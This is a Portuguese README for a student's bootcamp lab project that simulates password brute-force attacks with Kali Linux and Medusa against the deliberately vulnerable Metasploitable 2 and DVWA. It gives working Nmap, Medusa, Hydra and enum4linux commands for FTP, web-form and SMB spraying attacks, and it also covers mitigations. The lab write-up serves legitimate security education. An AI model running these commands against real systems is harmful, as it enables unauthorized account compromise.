> 🎓 **Resposta ao curso:** este projeto é a minha resposta prática ao bootcamp [Santander - Cibersegurança do Zero à Prática](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica), da DIO, feito em **20 de dezembro de 2026**.
>
> **O que fizemos:** simulamos ataques de força bruta (FTP, formulário web e SMB) com Kali Linux e Medusa, só em laboratório isolado, e documentamos as mitigações.

# 🔐 Ataques de Força Bruta de Senhas com Medusa e Kali Linux

> Projeto prático do desafio **DIO** — simulação de ataques de força bruta em um **ambiente controlado de laboratório**, utilizando **Kali Linux** e a ferramenta **Medusa** contra máquinas propositalmente vulneráveis (**Metasploitable 2** e **DVWA**), com foco em auditoria de segurança e **medidas de mitigação**.

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório tem finalidade **estritamente educacional** e foi executado em um **laboratório isolado**, com máquinas virtuais em **rede interna (host-only)**, sem qualquer conexão com a internet ou com sistemas de terceiros.

> **Realizar ataques de força bruta contra sistemas que você não possui ou para os quais não tem autorização explícita e por escrito é crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann", e Marco Civil da Internet). Use este conhecimento apenas para **defesa**, **pentest autorizado** e **estudo em ambiente próprio**.

---

## 🎯 Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços (**FTP**, **Web/HTTP**, **SMB**);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de senhas em ambiente controlado;
- Documentar processos técnicos de forma clara e reproduzível;
- Reconhecer vulnerabilidades comuns e **propor mitigações**;
- Usar o **GitHub como portfólio técnico**.

---

## 🧠 Fundamentos: Protocolos de Autenticação & Força Bruta

Um **ataque de força bruta** tenta descobrir uma credencial testando, de forma sistemática, muitas combinações de usuário/senha até acertar. Ele explora **autenticação fraca** (senhas curtas, previsíveis ou reutilizadas) e a **ausência de controles** como bloqueio de conta, rate limiting e MFA.

### Tipos de ataque

| Tipo | Descrição | Quando usar |
|------|-----------|-------------|
| **Dicionário** | Testa uma lista pré-definida de senhas prováveis (wordlist). | Rápido; senhas comuns/vazadas. |
| **Força bruta pura (permutação)** | Gera todas as combinações possíveis de um conjunto de caracteres. | Último recurso; muito lento. |
| **Híbrido** | Combina dicionário + regras (*mangling rules*) ou junção de listas (ex.: `senha` → `Senha@2024`). | Equilíbrio entre cobertura e tempo. |

### Variações relacionadas

- **Password Spraying** → testa **poucas senhas** (ex.: `Verao@2024`) contra **muitos usuários**. Evita bloqueio de conta, pois cada usuário recebe poucas tentativas.
- **Credential Stuffing** → reaproveita **pares usuário:senha já vazados** em outros serviços, apostando na reutilização de senhas.

---

## 🛠️ Ferramentas

| Ferramenta | Papel no laboratório |
|------------|----------------------|
| **Kali Linux** | Distribuição ofensiva (máquina atacante). |
| **Medusa** | Brute-forcer paralelo, modular e rápido (FTP, HTTP, SMB, SSH, etc.). |
| **Nmap** | Reconhecimento: descoberta de hosts, portas e serviços. |
| **Metasploitable 2** | Máquina-alvo vulnerável (FTP, SMB, serviços legados). |
| **DVWA** | *Damn Vulnerable Web Application* — alvo do ataque a formulário web. |
| **VirtualBox** | Virtualização das VMs e da rede host-only. |

### Por que Medusa?

- **Paralelismo** por host e por usuário (`-t` / `-T`) → mais rápido que ferramentas seriais.
- **Modular**: cada protocolo é um módulo (`-M ftp`, `-M http`, `-M smbnt`...).
- **Estável** para listas grandes e múltiplos alvos.

---

## 🧪 Arquitetura do Laboratório

```
┌─────────────────────────────────────────────────────────────┐
│                     VirtualBox (Host)                        │
│                                                              │
│   ┌────────────────────┐          ┌───────────────────────┐  │
│   │   KALI LINUX        │  Rede    │   METASPLOITABLE 2     │  │
│   │   (Atacante)        │  Interna │   (Alvo)               │  │
│   │   192.168.56.10     │◄────────►│   192.168.56.20        │  │
│   │   Medusa / Nmap     │ host-only│   FTP · SMB · DVWA     │  │
│   └────────────────────┘          └───────────────────────┘  │
│                                                              │
│         SEM acesso à Internet — ambiente isolado             │
└─────────────────────────────────────────────────────────────┘
```

> Os IPs acima são exemplos. Ajuste conforme o DHCP da sua rede host-only.

### Configuração da rede host-only (resumo)

1. VirtualBox → **Arquivo → Ferramentas → Gerenciador de Rede** → criar rede host-only (ex.: `vboxnet0`, faixa `192.168.56.0/24`).
2. Em **cada VM** → Configurações → Rede → Adaptador 1 → **Placa de rede somente-hospedeiro (host-only)**.
3. Isso garante comunicação **entre as VMs** sem exposição à internet.

Passo a passo detalhado: [`config/setup-ambiente.md`](config/setup-ambiente.md).

---

## 🔍 Etapa 0 — Reconhecimento com Nmap

Antes de atacar, é preciso **descobrir o alvo** e seus serviços.

```bash
# Descoberta de hosts ativos na rede host-only
nmap -sn 192.168.56.0/24

# Varredura de portas e serviços do alvo (com detecção de versão)
nmap -sV -p- 192.168.56.20

# Foco nos serviços deste laboratório
nmap -sV -p 21,139,445,80 192.168.56.20
```

Saída esperada (Metasploitable 2):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 (DVWA)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```

---

## 🎯 Cenário 1 — Força Bruta em FTP

O serviço **FTP** (porta 21) transmite credenciais em texto claro e, no Metasploitable, aceita autenticação por usuário/senha fracos.

### Comando

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 -f -v 4
```

| Flag | Significado |
|------|-------------|
| `-h` | Host alvo (use `-H arquivo` para vários alvos). |
| `-U` | Arquivo com lista de **usuários**. |
| `-P` | Arquivo com lista de **senhas**. |
| `-M ftp` | Módulo do protocolo FTP. |
| `-t 4` | 4 logins em paralelo (cuidado para não derrubar o serviço). |
| `-f` | Para no **primeiro par válido** por host. |
| `-v 4` | Verbosidade (mostra tentativas). |

> Para um único usuário conhecido, troque `-U` por `-u msfadmin`. Para uma única senha, `-p senha`.

### Resultado esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso

```bash
ftp 192.168.56.20
# Name: msfadmin   | Password: msfadmin
# ftp> ls
```

---

## 🌐 Cenário 2 — Força Bruta em Formulário Web (DVWA)

O **DVWA** expõe uma página de login. Vamos automatizar tentativas via o módulo **HTTP** do Medusa. O DVWA usa autenticação por **formulário + cookie de sessão**, então precisamos capturar o fluxo.

### Preparação

1. Acesse `http://192.168.56.20/dvwa/` e faça login inicial (`admin` / `password`) para **ajustar o nível de segurança para `low`** em *DVWA Security*.
2. Capture, no navegador (DevTools → Network) ou no Burp, a requisição `POST` de login: campos, URL e o cookie `PHPSESSID`.

### Comando (módulo `web-form`)

```bash
medusa -h 192.168.56.20 \
       -u admin \
       -P wordlists/senhas-comuns.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m FORM-DATA:"username=&USER&&password=&PASS&&Login=Login" \
       -m DENY-SIGNAL:"Login failed" \
       -t 2 -v 4
```

- `FORM` → caminho do formulário.
- `FORM-DATA` → corpo do POST; `&USER&` e `&PASS&` são substituídos pela wordlist.
- `DENY-SIGNAL` → texto que aparece **quando o login falha** (login bem-sucedido = ausência dessa string).

> 💡 **Alternativa com Hydra** (muitas vezes mais simples para DVWA, lidando com cookie de sessão):
>
> ```bash
> hydra 192.168.56.20 http-post-form \
>   "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: security=low; PHPSESSID=SEU_COOKIE" \
>   -l admin -P wordlists/senhas-comuns.txt
> ```

### Resultado esperado

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
```

---

## 🪟 Cenário 3 — Password Spraying em SMB + Enumeração de Usuários

Em **SMB** (portas 139/445), em vez de martelar um usuário, fazemos **spraying**: poucas senhas contra **vários usuários enumerados**, reduzindo risco de bloqueio.

### Passo 1 — Enumerar usuários

```bash
# Com enum4linux
enum4linux -U 192.168.56.20

# Alternativa moderna
enum4linux-ng -A 192.168.56.20

# Via nmap
nmap --script smb-enum-users -p 445 192.168.56.20
```

Salve os usuários encontrados em [`wordlists/usuarios-smb.txt`](wordlists/usuarios-smb.txt).

### Passo 2 — Password Spraying com Medusa

```bash
# UMA senha ("spray") contra MUITOS usuários = -p (senha única)
medusa -h 192.168.56.20 \
       -U wordlists/usuarios-smb.txt \
       -p 'Verao@2024' \
       -M smbnt \
       -t 1 -v 4
```

> **Por que `-t 1`?** No spraying, baixa concorrência e **poucas tentativas por conta** imitam o uso legítimo e evitam disparar bloqueios. Para testar algumas senhas, rode o comando novamente trocando `-p` (uma senha por rodada).

### Resultado esperado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação

```bash
smbclient -L //192.168.56.20 -U msfadmin
```

---

## 📂 Wordlists

Wordlists de exemplo (propositalmente pequenas, para fins didáticos) estão em [`wordlists/`](wordlists/):

| Arquivo | Conteúdo |
|---------|----------|
| [`usuarios.txt`](wordlists/usuarios.txt) | Usuários comuns (admin, root, msfadmin...). |
| [`senhas.txt`](wordlists/senhas.txt) | Senhas fracas clássicas. |
| [`senhas-comuns.txt`](wordlists/senhas-comuns.txt) | Top senhas vazadas (para DVWA). |
| [`usuarios-smb.txt`](wordlists/usuarios-smb.txt) | Preenchido após a enumeração SMB. |

No Kali, wordlists prontas e muito maiores ficam em `/usr/share/wordlists/` (ex.: `rockyou.txt`):

```bash
# Descompactar a rockyou (clássica)
gunzip /usr/share/wordlists/rockyou.txt.gz

# Gerar wordlist personalizada com crunch (ex.: 4 a 6 chars minúsculos)
crunch 4 6 abcdefghijklmnopqrstuvwxyz -o wordlists/custom.txt
```

Os scripts auxiliares de cada cenário estão em [`scripts/`](scripts/).

---

## 🛡️ Recomendações de Mitigação

As falhas exploradas acima têm defesas bem estabelecidas:

### Contra força bruta (geral)
- ✅ **Políticas de senha forte** (comprimento ≥ 12, complexidade, proibir senhas vazadas).
- ✅ **Bloqueio de conta / backoff** após N tentativas falhas (ex.: `fail2ban`, *account lockout*).
- ✅ **Rate limiting** e **throttling** progressivo por IP/usuário.
- ✅ **MFA / 2FA** — anula a maioria dos ataques baseados só em senha.
- ✅ **CAPTCHA** após algumas falhas em formulários web.
- ✅ **Monitoramento e alertas** (SIEM) para picos de falha de login.

### Por serviço
| Serviço | Mitigação específica |
|---------|----------------------|
| **FTP** | Substituir por **SFTP/FTPS**; desabilitar login anônimo; `fail2ban` com jail de FTP. |
| **Web (DVWA)** | CSRF tokens, lockout, CAPTCHA, WAF, logs de autenticação. |
| **SMB** | Desabilitar **SMBv1**; política de lockout no AD; senhas fortes; segmentação de rede; auditoria de logon. |

### Contra password spraying / credential stuffing
- ✅ Detectar **1 senha em muitas contas** (padrão típico de spraying).
- ✅ Verificar senhas contra listas de **vazamentos** (ex.: *Have I Been Pwned*).
- ✅ Alertar sobre **logins de locais/horários anômalos**.

---

## 📁 Estrutura do Repositório

```
brute-force-medusa-kali/
├── README.md                 # Este documento
├── config/
│   └── setup-ambiente.md     # Passo a passo das VMs e da rede host-only
├── scripts/
│   ├── 00-recon.sh           # Reconhecimento com Nmap
│   ├── 01-brute-ftp.sh       # Cenário 1 — FTP
│   ├── 02-brute-dvwa.sh      # Cenário 2 — Web form
│   └── 03-spray-smb.sh       # Cenário 3 — SMB spraying
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   ├── senhas-comuns.txt
│   └── usuarios-smb.txt
└── images/
    └── README.md             # Onde colocar as capturas de tela (evidências)
```

---

## 📸 Evidências

Coloque suas capturas de tela em [`images/`](images/) seguindo a convenção sugerida em [`images/README.md`](images/README.md) e referencie-as aqui, por exemplo:

```markdown
![Nmap - varredura de serviços](images/01-nmap-scan.png)
![Medusa - FTP SUCCESS](images/02-medusa-ftp.png)
```

---

## 📚 Recursos Úteis

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação (GitHub)](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)

---

## ✍️ Autoria

Projeto desenvolvido por **Laís Coutinho** como parte do desafio da [Digital Innovation One (DIO)](https://www.dio.me/).

> Baseado na aula *"Criando um Ataque Brute Force de senhas com Medusa e Kali Linux"*, de **Isadora Garcia Ferrão** (PhD in Computer Science — USP).

> 🤖 Ferramentas de **Inteligência Artificial** foram utilizadas como apoio na elaboração e organização da documentação necessária deste projeto.
